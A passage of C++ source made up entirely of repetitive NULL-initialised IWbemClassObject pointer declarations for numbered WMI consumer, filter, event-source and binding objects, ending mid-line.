        IWbemClassObject *pEventSourceClassInstance112 = NULL;
        IWbemClassObject *pBindingClassInstance112 = NULL;
        IWbemClassObject *pConsumerClassInstance113 = NULL;
        IWbemClassObject *pFilterClassInstance113 = NULL;
        IWbemClassObject *pEventSourceClassInstance113 = NULL;
        IWbemClassObject *pBindingClassInstance113 = NULL;
        IWbemClassObject *pConsumerClassInstance114 = NULL;
        IWbemClassObject *pFilterClassInstance114 = NULL;
        IWbemClassObject *pEventSourceClassInstance114 = NULL;
        IWbemClassObject *pBindingClassInstance114 = NULL;
        IWbemClassObject *pConsumerClassInstance115 = NULL;
        IWbemClassObject *pFilterClassInstance115 = NULL;
        IWbemClassObject *pEventSourceClassInstance115 = NULL;
        IWbemClassObject *pBindingClassInstance115 = NULL;
        IWbemClassObject *pConsumerClassInstance116 = NULL;
        IWbemClassObject *pFilterClassInstance116 = NULL;
        IWbemClassObject *pEventSourceClassInstance116 = NULL;
        IWbemClassObject *pBindingClassInstance116 = NULL;
        IWbemClassObject *pConsumerClassInstance117 = NULL;
        IWbemClassObject *pFilterClassInstance117 = NULL;
        IWbemClassObject *pEventSourceClassInstance117 = NULL;
        IWbemClassObject *pBindingClassInstance117 = NULL;
        IWbemClassObject *pConsumerClassInstance118 = NULL;
        IWbemClassObject *pFilterClassInstance118 = NULL;
        IWbemClassObject *pEventSourceClassInstance118 = NULL;
        IWbemClassObject *pBindingClassInstance118 = NULL;
        IWbemClassObject *pConsumerClassInstance119 = NULL;
        IWbemClassObject *pFilterClassInstance119 = NULL;
        IWbemClassObject *pEventSourceClassInstance119 = NULL;
        IWbemClassObject *pBindingClassInstance119 = NULL;
        IWbemClassObject *pConsumerClassInstance120 = NULL;
        IWbemClassObject *pFilterClassInstance120 = NULL;
        IWbemClassObject *pEventSourceClassInstance120 = NULL;
        IWbemClassObject *pBindingClassInstance120 = NULL;
        IWbemClassObject *pConsumerClassInstance121 = NULL;
        IWbemClassObject *pFilterClassInstance121 = NULL;
        IWbemClassObject *pEventSourceClassInstance121 = NULL;
        IWbemClassObject *pBindingClassInstance121 = NULL;
        IWbemClassObject *pConsumerClassInstance122 = NULL;
        IWbemClassObject *pFilterClassInstance122 = NULL;
        IWbemClassObject *pEventSourceClassInstance122 = NULL;
        IWbemClassObject *pBindingClassInstance122 = NULL;
        IWbemClassObject *pConsumerClassInstance123 = NULL;
        IWbemClassObject *pFilterClassInstance123 = NULL;
        IWbemClassObject *pEventSourceClassInstance123 = NULL;
        IWbemClassObject *pBindingClassInstance123 = NULL;
        IWbemClassObject *pConsumerClassInstance124 = NULL;
        IWbemClassObject *pFilterClassInstance124 = NULL;
        IWbemClassObject *pEventSourceClassInstance124 = NULL;
        IWbemClassObject *pBindingClassInstance124 = NULL;
        IWbemClassObject *pConsumerClassInstance125 = NULL;
        IWbemClassObject *pFilterClassInstance125 = NULL;
        IWbemClassObject *pEventSourceClassInstance125 = NULL;
        IWbemClassObject *pBindingClassInstance125 = NULL;
        IWbemClassObject *pConsumerClassInstance126 = NULL;
        IWbemClassObject *pFilterClassInstance126 = NULL;
        IWbemClassObject *pEventSourceClassInstance126 = NULL;
        IWbemClassObject *pBindingClassInstance126 = NULL;
        IWbemClassObject *pConsumerClassInstance127 = NULL;
        IWbemClassObject *pFilterClassInstance127 = NULL;
        IWbemClassObject *pEventSourceClassInstance127